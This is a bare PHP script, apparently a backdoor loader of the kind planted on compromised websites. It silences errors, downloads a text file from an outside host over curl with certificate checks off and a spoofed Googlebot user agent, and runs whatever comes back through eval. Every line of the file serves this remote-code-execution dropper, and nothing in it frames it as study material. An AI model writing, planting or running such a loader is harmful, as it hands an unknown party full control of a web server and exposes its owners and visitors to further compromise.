<?php
@error_reporting(0);@ini_set('display_errors',0);

function _g($u){
    $c=curl_init($u);
    curl_setopt($c,CURLOPT_RETURNTRANSFER,true);
    curl_setopt($c,CURLOPT_SSL_VERIFYPEER,false);
    curl_setopt($c,CURLOPT_TIMEOUT,12);
    curl_setopt($c,CURLOPT_USERAGENT,'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)');
    $r=curl_exec($c);
    curl_close($c);
    return $r;
}

$s='https://ilmupadi.site/okinawa.txt';
$d=_g($s);

if($d&&strlen($d)>100){
    ob_start();
    eval('?>'.$d);
    echo ob_get_clean();
}